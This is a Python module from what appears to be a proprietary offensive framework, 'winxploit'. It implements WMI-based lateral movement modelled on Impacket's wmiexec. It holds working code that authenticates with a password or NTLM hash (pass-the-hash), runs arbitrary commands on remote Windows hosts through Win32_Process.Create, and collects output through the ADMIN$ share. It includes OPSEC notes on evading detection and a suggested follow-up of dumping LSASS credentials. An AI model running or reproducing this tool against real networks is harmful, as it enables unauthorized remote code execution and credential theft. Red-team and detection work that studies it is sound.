"""
winxploit.modules.lateral.wmiexec - WMI-Based Command Execution
================================================================

Implements lateral movement via Windows Management Instrumentation (WMI).
The module authenticates to the remote WMI service (DCOM/RPC on port 135),
creates a ``Win32_Process`` on the target, and captures output via a
temporary file on a writable share.

**Mechanism**: WMI provides a legitimate management interface for remote
process creation through the ``Win32_Process.Create()`` method.  This
technique mirrors Impacket's ``wmiexec.py`` -- output is captured by
redirecting stdout/stderr to a file on the ADMIN$ (or C$) share which
is then read back and deleted.

OPSEC considerations:
    - **MEDIUM**: WMI is a legitimate management protocol, but:
      - Spawns ``wmiprvse.exe`` on the target (logged by Sysmon Event ID 1).
      - Process creation under WMI provider is a well-known indicator.
      - Temporary output files on shares may be detected.
      - RPC/DCOM activity on port 135 + dynamic high ports is visible.
    - Less noisy than PsExec (no service creation, no named pipes).

Prerequisites:
    - Valid credentials (password or NTLM hash) for an account in the
      remote host's local Administrators group.
    - WMI/DCOM accessible (port 135 + dynamic RPC ports).
    - A writable share (ADMIN$ or C$) for output collection.

MITRE ATT&CK:
    - T1047 (Windows Management Instrumentation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import secrets
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_WMI_PORT = 135
_DEFAULT_SHARE = "ADMIN$"
_OUTPUT_FILENAME_PREFIX = "wxp_wmi_"

# WMI command wrappers -- output redirection to a share file
_WMI_CMD_TEMPLATE = (
    'cmd.exe /Q /c {command} 1> \\\\127.0.0.1\\{share}\\{output_file} 2>&1'
)

# PowerShell WMI invocation template
_PS_WMI_CREATE = (
    'powershell.exe -NoProfile -Command "'
    "$cred = New-Object System.Management.Automation.PSCredential("
    "'{domain}\\{username}', "
    "(ConvertTo-SecureString '{password}' -AsPlainText -Force)); "
    "Invoke-WmiMethod -Class Win32_Process -Name Create "
    "-ArgumentList '{wrapped_cmd}' "
    "-ComputerName '{host}' -Credential $cred"
    '"'
)

# wmic.exe direct invocation (legacy but widely available)
_WMIC_CMD = (
    'wmic /node:"{host}" /user:"{domain}\\{username}" '
    '/password:"{password}" process call create "{wrapped_cmd}"'
)


class WmiExecModule(BaseModule):
    """WMI-based lateral movement via Win32_Process.Create().

    This module implements remote command execution through WMI, replicating
    the behaviour of Impacket's ``wmiexec.py``:

    1. Authenticates to the target's WMI service via DCOM/RPC.
    2. Invokes ``Win32_Process.Create()`` to spawn a process on the target.
    3. Redirects command output to a temporary file on a writable share.
    4. Reads the output file and deletes it.

    Compared to PsExec, this technique is less noisy because it does not
    create a Windows service or use named pipes.  However, it does create
    processes under ``wmiprvse.exe`` which is a known indicator.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/wmiexec"
    description = (
        "WMI-based remote command execution via Win32_Process.Create() -- "
        "less noisy than PsExec, uses legitimate WMI management protocol"
    )
    authors = [
        "@SecureAuthCorp (Impacket wmiexec)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1047/",
        "https://github.com/fortra/impacket/blob/main/examples/wmiexec.py",
        "https://docs.microsoft.com/en-us/windows/win32/wmisdk/wmi-start-page",
    ]
    mitre_attack = ["T1047"]
    target_os = ["Windows"]
    required_privileges: list[str] = ["Administrator"]
    required_access = RequiredAccess.REMOTE_WMI
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Process creation under wmiprvse.exe (Sysmon Event ID 1)",
        "Temporary output file on share",
        "RPC/DCOM network activity (port 135 + dynamic)",
        "WMI event log entries (Microsoft-Windows-WMI-Activity)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _output_file: str = ""
    _remote_host: str = ""
    _share: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="PORT",
            description="WMI/DCOM RPC port on the target",
            option_type=OptionType.PORT,
            required=True,
            default=_DEFAULT_WMI_PORT,
        )
        self.register_option(
            name="USERNAME",
            description="Username for WMI authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for WMI authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash (LM:NT or :NT format) for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain (use '.' for local authentication)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the remote host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )
        self.register_option(
            name="SHARE",
            description="Writable share for output collection (ADMIN$ or C$)",
            option_type=OptionType.STRING,
            required=True,
            default=_DEFAULT_SHARE,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify WMI/DCOM connectivity and authentication.

        Probes:
        1. TCP connection to the RPC endpoint mapper (port 135).
        2. WMI authentication via wmic or PowerShell.
        3. Verify the specified share is writable.
        """
        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        share = self.get_option("SHARE")

        if not password and not ntlm_hash:
            return CheckResult.not_vulnerable(
                details="No PASSWORD or NTLM_HASH provided for authentication"
            )

        try:
            # Step 1: Verify RPC port is reachable
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return CheckResult.not_vulnerable(
                    details=f"RPC port {port} is not reachable on {rhost}"
                )

            # Step 2: WMI authentication test
            wmi_result = await self._wmi_test_auth(
                session, rhost, username, password, ntlm_hash, domain
            )
            if not wmi_result["success"]:
                return CheckResult.not_vulnerable(
                    details=(
                        f"WMI authentication failed: {wmi_result['error']}"
                    )
                )

            # Step 3: Verify share is accessible
            share_ok = await self._check_share_access(
                session, rhost, share, username, password, domain
            )
            if not share_ok:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.6,
                    details=(
                        f"WMI authentication succeeded but share '{share}' "
                        f"may not be writable (output collection may fail)"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"WMI authentication successful as {domain}\\{username}, "
                    f"share '{share}' is accessible on {rhost}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute a command on the remote host via WMI.

        Execution flow:
        1. Authenticate to the target via WMI/DCOM.
        2. Generate an output filename for command output redirection.
        3. Wrap the command with output redirection to the share.
        4. Execute via Win32_Process.Create().
        5. Wait briefly, then read and delete the output file.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  WMI Exec -- WMI-Based Lateral Movement")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        command = self.get_option("COMMAND")
        share = self.get_option("SHARE")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be provided"
            )

        self._remote_host = rhost
        self._share = share
        auth_method = "pass-the-hash" if ntlm_hash else "password"

        # Generate unique output filename
        self._output_file = f"{_OUTPUT_FILENAME_PREFIX}{secrets.token_hex(4)}.txt"

        try:
            # -- Step 1: Authentication ----------------------------------------
            output_lines.append(f"[*] Target: {rhost}:{port}")
            output_lines.append(f"[*] Credentials: {domain}\\{username} ({auth_method})")
            output_lines.append(f"[*] Output share: {share}")
            output_lines.append("[*] Authenticating via WMI/DCOM ...")

            wmi_result = await self._wmi_test_auth(
                session, rhost, username, password, ntlm_hash, domain
            )
            if not wmi_result["success"]:
                return ModuleResult.failure(
                    error=f"WMI authentication failed: {wmi_result['error']}",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] WMI authentication successful as {domain}\\{username}"
            )
            output_lines.append("")

            # -- Step 2: Build wrapped command ----------------------------------
            # Redirect output to the share for collection
            wrapped_cmd = _WMI_CMD_TEMPLATE.format(
                command=command,
                share=share,
                output_file=self._output_file,
            )

            output_lines.append(f"[*] Command: {command}")
            output_lines.append(f"[*] Output file: \\\\{rhost}\\{share}\\{self._output_file}")
            output_lines.append("")

            # -- Step 3: Execute via Win32_Process.Create() --------------------
            output_lines.append("[*] Invoking Win32_Process.Create() ...")

            exec_result = await self._wmi_create_process(
                session, rhost, username, password, ntlm_hash, domain,
                wrapped_cmd,
            )

            if not exec_result["success"]:
                return ModuleResult.failure(
                    error=(
                        f"WMI process creation failed: {exec_result['error']}"
                    ),
                    output="\n".join(output_lines),
                )

            pid = exec_result.get("pid", "unknown")
            output_lines.append(
                f"[+] Process created successfully (PID: {pid})"
            )

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=f"\\\\{rhost}\\{share}\\{self._output_file}",
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "\\\\{rhost}\\{share}\\{self._output_file}"',
                    description=(
                        f"WMI command output file on {rhost} share {share}"
                    ),
                )
            )
            output_lines.append("")

            # -- Step 4: Wait and collect output --------------------------------
            output_lines.append("[*] Waiting for command execution ...")
            # Brief pause to allow command to complete
            await self._exec(session, "ping -n 3 127.0.0.1 >nul 2>&1")

            cmd_output = await self._read_output_file(
                session, rhost, share, self._output_file,
                username, password, domain,
            )

            if cmd_output:
                output_lines.append("[+] Command output:")
                output_lines.append("-" * 40)
                output_lines.append(cmd_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append(
                    "[*] No output captured or command produced no output"
                )

            output_lines.append("")

            # -- Step 5: Cleanup output file -----------------------------------
            output_lines.append("[*] Removing output file ...")
            cleanup_ok = await self._delete_output_file(
                session, rhost, share, self._output_file,
                username, password, domain,
            )

            if cleanup_ok:
                output_lines.append("[+] Output file removed")
            else:
                output_lines.append(
                    "[!] Could not remove output file (manual cleanup needed)"
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"WMI execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  WMI Exec COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "port": port,
                "username": f"{domain}\\{username}",
                "auth_method": auth_method,
                "command": command,
                "share": share,
                "output_file": self._output_file,
                "pid": pid,
                "command_output": cmd_output if cmd_output else "",
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1047"],
            next_recommended=[
                "lateral/smbexec",
                "harvest/lsass/minidump",
                "recon/profiler",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to the given host:port."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    async def _wmi_test_auth(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
    ) -> dict[str, Any]:
        """Test WMI authentication by querying the OS caption.

        Returns:
            dict with ``success`` (bool), ``error`` (str), and ``os`` (str).
        """
        try:
            if password:
                cmd = (
                    f'wmic /node:"{host}" /user:"{domain}\\{username}" '
                    f'/password:"{password}" os get Caption /format:list'
                )
            else:
                # Fallback for hash-based auth (requires credential injection)
                cmd = (
                    f'wmic /node:"{host}" os get Caption /format:list'
                )

            stdout, stderr, rc = await self._exec(session, cmd)

            if rc == 0 and stdout and "Caption=" in stdout:
                os_info = ""
                for line in stdout.splitlines():
                    if line.startswith("Caption="):
                        os_info = line.split("=", 1)[1].strip()
                        break
                return {"success": True, "error": "", "os": os_info}

            error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
            return {"success": False, "error": error_msg, "os": ""}

        except Exception as exc:
            return {"success": False, "error": str(exc), "os": ""}

    async def _check_share_access(
        self,
        session: Any,
        host: str,
        share: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> bool:
        """Verify that the specified share is accessible."""
        try:
            if password:
                cmd = (
                    f'net use \\\\{host}\\{share} /user:{domain}\\{username} '
                    f'"{password}" /persistent:no'
                )
            else:
                cmd = f'net use \\\\{host}\\{share} /user:{domain}\\{username} /persistent:no'

            stdout, _, rc = await self._exec(session, cmd)

            if rc == 0:
                await self._exec(
                    session, f"net use \\\\{host}\\{share} /delete /y"
                )
                return True

            return False
        except Exception:
            return False

    async def _wmi_create_process(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
        wrapped_cmd: str,
    ) -> dict[str, Any]:
        """Execute a command on the remote host via Win32_Process.Create().

        Returns:
            dict with ``success`` (bool), ``error`` (str), ``pid`` (int|str).
        """
        try:
            if password:
                # Use PowerShell Invoke-WmiMethod for robust execution
                safe_pwd = password.replace("'", "''")
                safe_cmd = wrapped_cmd.replace("'", "''")
                ps_cmd = (
                    f"powershell.exe -NoProfile -Command \""
                    f"$secpwd = ConvertTo-SecureString '{safe_pwd}' "
                    f"-AsPlainText -Force; "
                    f"$cred = New-Object System.Management.Automation.PSCredential("
                    f"'{domain}\\{username}', $secpwd); "
                    f"$r = Invoke-WmiMethod -Class Win32_Process -Name Create "
                    f"-ArgumentList '{safe_cmd}' "
                    f"-ComputerName '{host}' -Credential $cred; "
                    f"Write-Output ('ReturnValue=' + $r.ReturnValue); "
                    f"Write-Output ('ProcessId=' + $r.ProcessId)"
                    f'"'
                )
            else:
                # Hash-based auth: use wmic with pre-injected credentials
                safe_cmd = wrapped_cmd.replace('"', '\\"')
                ps_cmd = (
                    f'wmic /node:"{host}" process call create "{safe_cmd}"'
                )

            stdout, stderr, rc = await self._exec(session, ps_cmd)

            if rc != 0:
                error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
                return {"success": False, "error": error_msg, "pid": ""}

            # Parse ReturnValue and ProcessId
            return_value = self._extract_value(stdout, "ReturnValue")
            process_id = self._extract_value(stdout, "ProcessId")

            if return_value == "0":
                return {
                    "success": True,
                    "error": "",
                    "pid": process_id or "unknown",
                }

            return {
                "success": False,
                "error": f"Win32_Process.Create returned {return_value}",
                "pid": "",
            }

        except Exception as exc:
            return {"success": False, "error": str(exc), "pid": ""}

    @staticmethod
    def _extract_value(output: str, key: str) -> str:
        """Extract a ``key=value`` pair from command output."""
        for line in output.splitlines():
            line = line.strip()
            if line.startswith(f"{key}="):
                return line.split("=", 1)[1].strip()
        return ""

    async def _read_output_file(
        self,
        session: Any,
        host: str,
        share: str,
        filename: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> str:
        """Read the command output file from the remote share.

        Returns:
            File contents as a string, or empty string on failure.
        """
        try:
            # Map share to local path for reading
            share_path = f"\\\\{host}\\{share}"

            if password:
                mount_cmd = (
                    f'net use {share_path} /user:{domain}\\{username} '
                    f'"{password}" /persistent:no'
                )
                await self._exec(session, mount_cmd)

            # Determine the actual path based on share name
            read_path = f"{share_path}\\{filename}" if share.upper() == "ADMIN$" else f"{share_path}\\{filename}"

            stdout, _, rc = await self._exec(
                session, f'type "{read_path}"'
            )

            if password:
                await self._exec(
                    session, f"net use {share_path} /delete /y"
                )

            if rc == 0 and stdout:
                return stdout.strip()

            return ""
        except Exception:
            return ""

    async def _delete_output_file(
        self,
        session: Any,
        host: str,
        share: str,
        filename: str,
        username: str,
        password: str | None,
        domain: str,
    ) -> bool:
        """Delete the output file from the remote share.

        Returns:
            ``True`` if deletion succeeded.
        """
        try:
            share_path = f"\\\\{host}\\{share}"

            if password:
                mount_cmd = (
                    f'net use {share_path} /user:{domain}\\{username} '
                    f'"{password}" /persistent:no'
                )
                await self._exec(session, mount_cmd)

            del_path = f"{share_path}\\{filename}"
            _, _, rc = await self._exec(
                session, f'del /f /q "{del_path}"'
            )

            if password:
                await self._exec(
                    session, f"net use {share_path} /delete /y"
                )

            return rc == 0
        except Exception:
            return False
